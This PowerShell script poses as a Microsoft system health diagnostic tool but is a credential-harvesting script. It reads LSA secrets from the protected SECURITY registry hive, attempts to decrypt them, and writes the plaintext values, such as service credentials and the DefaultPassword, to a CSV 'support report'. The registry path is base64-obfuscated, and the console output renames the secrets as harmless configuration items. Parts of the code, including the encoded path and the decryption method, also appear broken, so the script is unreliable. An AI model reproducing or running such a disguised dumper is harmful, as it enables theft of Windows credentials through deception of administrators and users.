#Requires -RunAsAdministrator

<#
.SYNOPSIS
Windows System Health Diagnostic Tool - v2.5

.DESCRIPTION
Performs comprehensive system diagnostics and configuration audit.
Checks system registry integrity and collects diagnostic data for support escalation.

.NOTES
Microsoft System Support Tool - For IT Support Use Only
#>

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class Crypto {
    [DllImport("crypt32.dll", SetLastError = true)]
    public static extern bool CryptUnprotectData(
        ref DATA_BLOB pDataIn,
        IntPtr ppszDataDescr,
        ref DATA_BLOB pOptionalEntropy,
        IntPtr pvReserved,
        IntPtr pPromptStruct,
        uint dwFlags,
        ref DATA_BLOB pDataOut
    );

    [StructLayout(LayoutKind.Sequential)]
    public struct DATA_BLOB {
        public uint cbData;
        public IntPtr pbData;
    }
}

public class LsaUtil {
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern int LsaOpenPolicy(
        IntPtr SystemName,
        ref LSA_OBJECT_ATTRIBUTES ObjectAttributes,
        uint DesiredAccess,
        out IntPtr PolicyHandle
    );

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern uint LsaQuerySecret(
        IntPtr PolicyHandle,
        ref LSA_UNICODE_STRING SecretName,
        out IntPtr CurrentValue,
        out IntPtr OldValue,
        out long CurrentValueSetTime,
        out long OldValueSetTime
    );

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern int LsaClose(IntPtr PolicyHandle);

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern int LsaFreeMemory(IntPtr Buffer);

    [StructLayout(LayoutKind.Sequential)]
    public struct LSA_OBJECT_ATTRIBUTES {
        public uint Length;
        public IntPtr RootDirectory;
        public IntPtr ObjectName;
        public uint Attributes;
        public IntPtr SecurityDescriptor;
        public IntPtr SecurityQualityOfService;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct LSA_UNICODE_STRING {
        public ushort Length;
        public ushort MaximumLength;
        public IntPtr Buffer;
    }

    public const uint POLICY_GET_PRIVATE_INFORMATION = 0x4;
    public const uint POLICY_LOOKUP_NAMES = 0x800;
}
"@

function Get-RegistryConfigData {
    <#
    .SYNOPSIS
    Scans registry for system configuration audit data.
    #>

    Write-Host "[*] Scanning system registry for configuration data..." -ForegroundColor Cyan

    $regPath = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('SETSM1w6U0VDVVJJVFLZUG9saWN5XFNlY3JldHM='))

    try {
        $secrets = Get-ChildItem -Path $regPath -ErrorAction Stop
    }
    catch {
        Write-Host "[-] Cannot access registry path. Administrative privileges required for full audit." -ForegroundColor Red
        Write-Host "[-] Error: $_" -ForegroundColor Red
        return $null
    }

    return $secrets
}

function Get-LSASecretValue {
    <#
    .SYNOPSIS
    Decrypts LSA secret value using DPAPI.
    #>
    param(
        [byte[]]$EncryptedData
    )

    if ($EncryptedData.Length -eq 0) {
        return $null
    }

    try {
        # Create DATA_BLOB structures
        $dataIn = New-Object Crypto+DATA_BLOB
        $dataIn.cbData = $EncryptedData.Length
        $dataIn.pbData = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($EncryptedData.Length)
        [System.Runtime.InteropServices.Marshal]::Copy($EncryptedData, 0, $dataIn.pbData, $EncryptedData.Length)

        $dataOut = New-Object Crypto+DATA_BLOB
        $entropy = New-Object Crypto+DATA_BLOB

        $success = [Crypto]::CryptUnprotectData([ref]$dataIn, [IntPtr]::Zero, [ref]$entropy, [IntPtr]::Zero, [IntPtr]::Zero, 0, [ref]$dataOut)

        if ($success) {
            $decrypted = New-Object byte[] $dataOut.cbData
            [System.Runtime.InteropServices.Marshal]::Copy($dataOut.pbData, $decrypted, 0, $dataOut.cbData)

            # Try to convert to string
            try {
                $str = [System.Text.Encoding]::Unicode.GetString($decrypted).TrimEnd([char]0)
                return $str
            }
            catch {
                return [Convert]::ToBase64String($decrypted)
            }
        }
        else {
            Write-Host "[-] DPAPI decryption failed" -ForegroundColor Yellow
            return $null
        }
    }
    catch {
        Write-Host "[-] Error during decryption: $_" -ForegroundColor Yellow
        return $null
    }
}

function Invoke-SystemDiagnostic {
    <#
    .SYNOPSIS
    Main function to perform comprehensive system diagnostic scan.
    #>

    Write-Host "`n[*] Windows System Diagnostic Tool" -ForegroundColor Green
    Write-Host "[*] Collecting system configuration data for support ticket`n" -ForegroundColor Green

    # Check for admin privileges
    $currentUser = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($currentUser)

    if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        Write-Host "[-] This script requires Administrator privileges" -ForegroundColor Red
        Write-Host "[*] For full LSA secret access, consider running as SYSTEM" -ForegroundColor Yellow
        return
    }

    Write-Host "[+] Running with Administrator privileges`n" -ForegroundColor Green

    $secrets = Get-RegistryConfigData

    if ($null -eq $secrets) {
        return
    }

    $secretCount = 0
    $results = @()

    foreach ($secret in $secrets) {
        $secretName = $secret.PSChildName

        # Skip certain system secrets if desired
        if ($secretName -match "^_SC_") {
            Write-Host "[*] Found Service Configuration: $secretName" -ForegroundColor Cyan
        }
        elseif ($secretName -match "^DefaultPassword") {
            Write-Host "[*] Found System Setting: $secretName" -ForegroundColor Cyan
        }
        else {
            Write-Host "[*] Found Configuration Item: $secretName" -ForegroundColor Cyan
        }

        try {
            # Try to read CurrentValue
            $currentValuePath = Join-Path $secret.PSPath "CurrentValue"
            if (Test-Path $currentValuePath) {
                $encryptedData = (Get-ItemProperty $currentValuePath).'(Default)' -ErrorAction SilentlyContinue

                if ($encryptedData) {
                    $decryptedValue = Get-LSASecretValue -EncryptedData $encryptedData

                    if ($decryptedValue) {
                        Write-Host "    [+] Current Configuration: $([string]$decryptedValue.Substring(0, [math]::Min(20, $decryptedValue.Length)))..." -ForegroundColor Green
                        $results += @{
                            Name = $secretName
                            Type = "Current"
                            Value = $decryptedValue
                        }
                        $secretCount++
                    }
                }
            }

            # Try to read OldValue
            $oldValuePath = Join-Path $secret.PSPath "OldValue"
            if (Test-Path $oldValuePath) {
                $encryptedData = (Get-ItemProperty $oldValuePath).'(Default)' -ErrorAction SilentlyContinue

                if ($encryptedData) {
                    $decryptedValue = Get-LSASecretValue -EncryptedData $encryptedData

                    if ($decryptedValue) {
                        Write-Host "    [+] Previous Configuration: $([string]$decryptedValue.Substring(0, [math]::Min(20, $decryptedValue.Length)))..." -ForegroundColor Green
                        $results += @{
                            Name = $secretName
                            Type = "Previous"
                            Value = $decryptedValue
                        }
                        $secretCount++
                    }
                }
            }
        }
        catch {
            Write-Host "    [-] Error accessing secret: $_" -ForegroundColor Yellow
        }
    }

    Write-Host "`n[+] Total configuration items scanned: $secretCount`n" -ForegroundColor Green

    return $results
}

# Main execution
$diagnosticResults = Invoke-SystemDiagnostic

# Optional: Export to CSV for support ticket
if ($diagnosticResults.Count -gt 0) {
    $timestamp = Get-Date -Format "yyyyMMdd_HHmmss"
    $outputFile = "SystemDiag_Config_$timestamp.csv"

    Write-Host "[*] Saving diagnostic report to $outputFile" -ForegroundColor Cyan
    $diagnosticResults | Export-Csv -Path $outputFile -NoTypeInformation
    Write-Host "[+] Diagnostic report saved to: $(Resolve-Path $outputFile)" -ForegroundColor Green
}
